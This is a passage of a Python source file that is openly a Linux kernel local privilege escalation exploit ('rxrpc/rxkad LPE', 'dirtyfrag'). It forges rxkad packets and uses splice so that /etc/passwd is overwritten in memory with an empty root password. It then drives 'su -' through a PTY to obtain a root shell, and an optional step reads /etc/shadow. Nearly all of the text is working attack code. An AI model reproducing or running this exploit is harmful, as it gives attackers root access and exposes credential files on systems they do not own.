    op_fd.setsockopt(SOL_ALG, ALG_SET_IV, struct.pack('<I', 8) + iv)
    op_fd.sendall(data)
    result = b''
    while len(result) < len(data):
        chunk = op_fd.recv(len(data) - len(result))
        if not chunk: break
        result += chunk
    op_fd.close()
    return result

def _csum_iv(epoch, cid, sec_ix, key):
    s = _alg_pcbc_fcrypt(key)
    out = _alg_op(s, ALG_OP_ENCRYPT, key, pack('>IIII', epoch, cid, 0, sec_ix))
    s.close()
    return out[8:16]

def _cksum(cid, call_id, seq, key, iv):
    s = _alg_pcbc_fcrypt(key)
    x = (cid & 3) << 30 | (seq & 0x3fffffff)
    out = _alg_op(s, ALG_OP_ENCRYPT, iv, pack('>II', call_id, x))
    s.close()
    y = unpack('>I', out[4:8])[0]
    v = (y >> 16) & 0xffff
    return v if v else 1

def _srx(family, svc, ttype, port, addr=0x7F000001):
    b = bytearray(128)
    struct.pack_into('<HHHH', b, 0, family, svc, ttype, 16)
    struct.pack_into('<H', b, 8, AF_INET)
    struct.pack_into('>H', b, 10, port)
    struct.pack_into('<I', b, 12, addr)
    return bytes(b)

def _rxrpc_client(port, keyname):
    fd = socket.socket(AF_RXRPC, SOCK_DGRAM, AF_INET)
    fd.setsockopt(SOL_RXRPC, RXRPC_SECURITY_KEY, keyname.encode())
    fd.setsockopt(SOL_RXRPC, RXRPC_MIN_SECURITY_LEVEL, struct.pack('<I', RXRPC_SECURITY_AUTH))
    fd.bind(_srx(AF_RXRPC, 0, SOCK_DGRAM, port))
    return fd

def _initiate_call(cli_fd, srv_port, svc_id, call_id):
    data = b"PINGPING"
    tgt = _srx(AF_RXRPC, svc_id, SOCK_DGRAM, srv_port)
    import array
    cm = array.array('B', b'\x00' * 24)
    struct.pack_into('<IHH', cm, 0, 16, SOL_RXRPC, RXRPC_USER_CALL_ID)
    struct.pack_into('<Q', cm, 16, call_id)
    old = fcntl.fcntl(cli_fd, fcntl.F_GETFL)
    fcntl.fcntl(cli_fd, fcntl.F_SETFL, old | os.O_NONBLOCK)
    try:
        cli_fd.sendmsg([data], [(socket.SOL_SOCKET, 0, bytes(cm))], 0, tgt)
    except BlockingIOError:
        pass
    except OSError:
        fcntl.fcntl(cli_fd, fcntl.F_SETFL, old)
        return False
    fcntl.fcntl(cli_fd, fcntl.F_SETFL, old)
    return True

def _udp_srv(port):
    s = socket.socket(AF_INET, SOCK_DGRAM, 0)
    s.bind(("127.0.0.1", port))
    return s

def _udp_recv(s, timeout_s):
    r, _, _ = select.select([s], [], [], timeout_s)
    if not r: return None, None
    return s.recvfrom(2048)

def _whdr_parse(d):
    if len(d) < 28: return None
    v = unpack('>IIIIIBBBBHH', d[:28])
    return dict(zip(('epoch','cid','callN','seq','serial','type','flags',
                     'uStatus','secIdx','cksum','svcId'), v))

def _whdr_build(**kw):
    return pack('>IIIIIBBBBHH',
                kw.get('epoch',0), kw.get('cid',0), kw.get('callN',0),
                kw.get('seq',0), kw.get('serial',0), kw.get('type',0),
                kw.get('flags',0), 0, kw.get('secIdx',2),
                kw.get('cksum',0), kw.get('svcId',0))

_tseq = [0]

def _trigger(tfd, off, length):
    seq = _tseq[0]; _tseq[0] += 1
    kn = f"evil{seq}"
    key = _add_key(kn)
    if key < 0:
        if seq < 5: WARN("add_key(%s) failed", kn)
        return False

    pS = 7777 + (seq * 2 % 200)
    pC = pS + 1
    svc = 1234

    try:
        us = _udp_srv(pS)
    except OSError:
        if seq < 5: WARN("udp_srv(%u) failed", pS)
        sys_keyctl(3, key)
        return False

    try:
        rx = _rxrpc_client(pC, kn)
    except OSError as e:
        if seq < 5: WARN("rxrpc_client: %s", e)
        us.close(); sys_keyctl(3, key)
        return False

    if not _initiate_call(rx, pS, svc, 0xDEAD):
        if seq < 5: WARN("initiate_call failed")
        rx.close(); us.close(); sys_keyctl(3, key)
        return False

    pkt, addr = _udp_recv(us, 1.5)
    if pkt is None or len(pkt) < 28:
        if seq < 5: WARN("no packet from client")
        rx.close(); us.close(); sys_keyctl(3, key)
        return False
    assert addr is not None

    w = _whdr_parse(pkt)
    if w is None:
        rx.close(); us.close(); sys_keyctl(3, key)
        return False
    epoch, cid, callN, svc_in = w['epoch'], w['cid'], w['callN'], w['svcId']
    cli_port = addr[1]

    ch = _whdr_build(epoch=epoch, cid=cid, serial=0x10000,
                     type=RXRPC_PACKET_TYPE_CHALLENGE, secIdx=2, svcId=svc_in)
    ch += pack('>IIII', 2, 0xDEADBEEF, 1, 0)
    us.sendto(ch, ("127.0.0.1", cli_port))

    for _ in range(4):
        if _udp_recv(us, 0.5)[0] is None: break

    try:
        iv = _csum_iv(epoch, cid, 2, bytes(SESSION_KEY))
        ck = _cksum(cid, callN, 1, bytes(SESSION_KEY), iv)
    except OSError as e:
        WARN("csum/cksum: %s", e)
        rx.close(); us.close(); sys_keyctl(3, key)
        return False

    mal = _whdr_build(epoch=epoch, cid=cid, callN=callN, seq=1, serial=0x42000,
                       type=RXRPC_PACKET_TYPE_DATA, flags=RXRPC_LAST_PACKET,
                       secIdx=2, cksum=ck, svcId=svc_in)

    us.connect(("127.0.0.1", cli_port))
    r, w = os.pipe()
    try:
        os.write(w, mal)
        os.splice(tfd, off, w, None, length, SPLICE_F_NONBLOCK)
        os.splice(r, None, us.fileno(), None, len(mal) + length, 0)
    except OSError:
        os.close(r); os.close(w)
        rx.close(); us.close(); sys_keyctl(3, key)
        return False
    os.close(r); os.close(w)

    old = fcntl.fcntl(rx, fcntl.F_GETFL)
    fcntl.fcntl(rx, fcntl.F_SETFL, old | os.O_NONBLOCK)
    for _ in range(5):
        try:
            rx.recv(2048); break
        except BlockingIOError:
            time.sleep(0.02)
        except OSError:
            break
    fcntl.fcntl(rx, fcntl.F_SETFL, old)
    rx.close(); us.close(); sys_keyctl(3, key)
    return True

def _vis(b):
    return "".join(chr(c) if 32 <= c < 127 else '.' for c in b)

def rxrpc_lpe_main():
    print("\n=== rxrpc/rxkad LPE EXPLOIT ===", file=sys.stderr)

    if os.getenv("POC_UNSHARE") == '1' and os.getenv("POC_NO_UNSHARE") != '1':
        _do_unshare()

    try:
        d = socket.socket(AF_RXRPC, SOCK_DGRAM, AF_INET); d.close()
        LOG("rxrpc module autoloaded")
    except OSError as e:
        WARN("socket(AF_RXRPC): %s", e)
        return False

    tgt = os.getenv("POC_TARGET_FILE") or "/etc/passwd"
    rfd = os.open(tgt, os.O_RDONLY)
    if os.fstat(rfd).st_size < 32:
        WARN("target too small")
        return False

    fsz = os.fstat(rfd).st_size
    mm = mmap.mmap(rfd, min(fsz, 4096), mmap.MAP_SHARED, mmap.PROT_READ)
    if mm[:9] == b"root::0:0":
        LOG("already patched")
        mm.close(); os.close(rfd)
        return True

    print("[*] BEFORE: '%s'" % _vis(mm[:32]), file=sys.stderr)

    Ca = os.pread(rfd, 8, 4)
    Cb = os.pread(rfd, 8, 6)
    Cc = os.pread(rfd, 8, 8)

    _fcrypt_init()
    s0 = _fc_setkey(b'\x00'*8)
    pv = _fc_decrypt(s0, bytes([0x0E,0x09,0x00,0xC7,0x3E,0xF7,0xED,0x41]))
    assert pv == b'\x00'*8, "fcrypt selftest failed"
    LOG("fcrypt selftest OK")

    mi = int(os.getenv("LPE_MAX_ITERS", "10000000000"))
    sb = int(time.time()) * 0x100000001 ^ os.getpid()
    se = os.getenv("LPE_SEED")
    if se: sb = int(se)

    print("\n=== STAGE 1a: K_A (chars 4-5 = \"::\") ===", file=sys.stderr)
    Ka, Pa = _find_K(Ca, mi, _chk_pa, sb, "K_A")
    if not Ka:
        WARN("K_A exhausted"); return False
    assert Pa is not None

    Cb_act = Pa[2:8] + Cb[6:8]
    LOG("Cb_actual = %s", Cb_act.hex())

    print("\n=== STAGE 1b: K_B (chars 6-7 = \"0:\") ===", file=sys.stderr)
    Kb, Pb = _find_K(Cb_act, mi, _chk_pb, sb ^ 0xa5a5a5a5a5a5a5a5, "K_B")
    if not Kb:
        WARN("K_B exhausted"); return False
    assert Pb is not None

    Cc_act = Pb[2:8] + Cc[6:8]
    LOG("Cc_actual = %s", Cc_act.hex())

    print("\n=== STAGE 1c: K_C (chars 8-15 = \"0:GGGGGG:\") ===", file=sys.stderr)
    Kc, Pc = _find_K(Cc_act, mi, _chk_pc, sb ^ 0x5a5a5a5a5a5a5a5a, "K_C")
    if not Kc:
        WARN("K_C exhausted"); return False
    assert Pc is not None

    pred = "root" + _vis(Pa[:2]) + _vis(Pb[:2]) + _vis(Pc[:8])
    print("\n[+] predicted: \"%s/root:/bin/bash\"" % pred, file=sys.stderr)

    print("\n=== STAGE 2a: trigger A @ 4 ===", file=sys.stderr)
    SESSION_KEY[:] = Ka
    if not _trigger(rfd, 4, 8):
        WARN("trigger A failed"); return False

    print("\n=== STAGE 2b: trigger B @ 6 ===", file=sys.stderr)
    SESSION_KEY[:] = Kb
    if not _trigger(rfd, 6, 8):
        WARN("trigger B failed"); return False

    print("\n=== STAGE 2c: trigger C @ 8 ===", file=sys.stderr)
    SESSION_KEY[:] = Kc
    if not _trigger(rfd, 8, 8):
        WARN("trigger C failed"); return False

    print("[*] AFTER:  '%s'" % _vis(mm[:32]), file=sys.stderr)

    m = mm[:]
    if not (m[4]==0x3a and m[5]==0x3a and m[6]==0x30 and m[7]==0x3a and
            m[8]==0x30 and m[9]==0x3a and m[15]==0x3a):
        WARN("sanity check failed"); return False

    print("\n[!!!] HIT — root entry empty passwd", file=sys.stderr)

    try:
        import subprocess
        r = subprocess.run(["getent","passwd","root"], capture_output=True, text=True)
        if r.stdout: print("[getent] %s" % r.stdout, file=sys.stderr)
    except Exception: pass

    mm.close(); os.close(rfd)

    if os.getenv("DIRTYFRAG_CORRUPT_ONLY") == '1':
        return True
    return _run_pty()

# ── PTY bridge ───────────────────────────────────────────────────────────────

def _su_patched():
    try:
        fd = os.open("/usr/bin/su", os.O_RDONLY)
        got = os.pread(fd, 8, 0x78); os.close(fd)
        return got == SU_MARKER
    except OSError: return False

def _pw_patched():
    try:
        fd = os.open("/etc/passwd", os.O_RDONLY)
        h = os.pread(fd, 16, 0); os.close(fd)
        return h[:9] == b"root::0:0"
    except OSError: return False

def _run_pty():
    master, slave = pty.openpty()
    try:
        try:
            ws = fcntl.ioctl(sys.stdin.fileno(), termios.TIOCGWINSZ, b'\x00'*8)
            fcntl.ioctl(master, termios.TIOCSWINSZ, ws)
        except OSError: pass

        pid = os.fork()
        if pid == 0:
            os.close(master)
            os.setsid()
            sf = os.open(os.ttyname(slave), os.O_RDWR)
            os.close(slave)
            try: fcntl.ioctl(sf, termios.TIOCSCTTY, 0)
            except OSError: pass
            os.dup2(sf, 0); os.dup2(sf, 1); os.dup2(sf, 2)
            if sf > 2: os.close(sf)
            for p in ("/bin/su","/usr/bin/su","/sbin/su","/usr/sbin/su"):
                try: os.execv(p, ["su", "-"])
                except FileNotFoundError: continue
            os.execvp("su", ["su", "-"])
            os._exit(127)

        os.close(slave)
        signal.signal(signal.SIGTTOU, signal.SIG_IGN)
        signal.signal(signal.SIGTTIN, signal.SIG_IGN)
        signal.signal(signal.SIGPIPE, signal.SIG_IGN)
        signal.signal(signal.SIGHUP, signal.SIG_IGN)

        restore = False
        saved = None
        try:
            saved = termios.tcgetattr(sys.stdin.fileno())
            tty.setraw(sys.stdin.fileno())
            restore = True
        except termios.error: pass

        pw_sent = False
        eof = False
        saw = False
        tms = 0
        auto_v = os.getenv("LPE_AUTO_VERIFY") == '1'
        v_sent = False

        while True:
            fds = []
            if not eof:
                try: fds.append(sys.stdin.fileno())
                except OSError: eof = True
            fds.append(master)

            try: r, _, _ = select.select(fds, [], [], 0.2)
            except (OSError, ValueError): break
            tms += 200

            if master in r:
                try: data = os.read(master, 4096)
                except OSError: break
                if not data: break
                saw = True
                os.write(sys.stdout.fileno(), data)
                if not pw_sent and len(data) < 4096:
                    if b'Password' in data or b'password' in data:
                        os.write(master, b'\n'); pw_sent = True

            if not eof and sys.stdin.fileno() in r:
                try: data = os.read(sys.stdin.fileno(), 4096)
                except OSError: eof = True
                else:
                    if not data: eof = True
                    else: os.write(master, data)

            if not pw_sent and not saw and tms >= 1500:
                os.write(master, b'\n'); pw_sent = True

            if auto_v and not v_sent and tms >= 1000:
                os.write(master, b"id; whoami; cat /etc/shadow | head -2; exit\n")
                v_sent = True

            try:
                wp, st = os.waitpid(pid, os.WNOHANG)
                if wp == pid:
                    for _ in range(5):
                        try:
                            r2, _, _ = select.select([master], [], [], 0.05)
                            if not r2: break
                            d = os.read(master, 4096)
                            if not d: break
                            os.write(sys.stdout.fileno(), d)
                        except OSError: break
                    break
            except ChildProcessError: break

        if restore and saved:
            termios.tcsetattr(sys.stdin.fileno(), termios.TCSANOW, saved)
        os.close(master)
    except Exception as e:
        WARN("PTY: %s", e)
        return False
    return True

# ── main ─────────────────────────────────────────────────────────────────────

def main():
    global VERBOSE
    force_esp = force_rx = False
    for a in sys.argv[1:]:
        if a in ('-v', '--verbose'): VERBOSE = True
        elif a == '--force-esp': force_esp = True
        elif a == '--force-rxrpc': force_rx = True
    if os.getenv("DIRTYFRAG_VERBOSE"): VERBOSE = True

    if os.getuid() == 0:
        os.execvp("/bin/bash", ["bash"])

    if force_rx:
        rxrpc_lpe_main()
        for _ in range(3):
            if _pw_patched(): break
            rxrpc_lpe_main()
    elif force_esp:
        su_lpe_main()
    else:
        su_lpe_main()
        if not _su_patched():
            rxrpc_lpe_main()
            for _ in range(3):
                if _pw_patched(): break
                rxrpc_lpe_main()

    if _su_patched() or _pw_patched():
        _run_pty()
        return

    print("dirtyfrag: failed", file=sys.stderr)
    sys.exit(1)

if __name__ == "__main__":
    main()
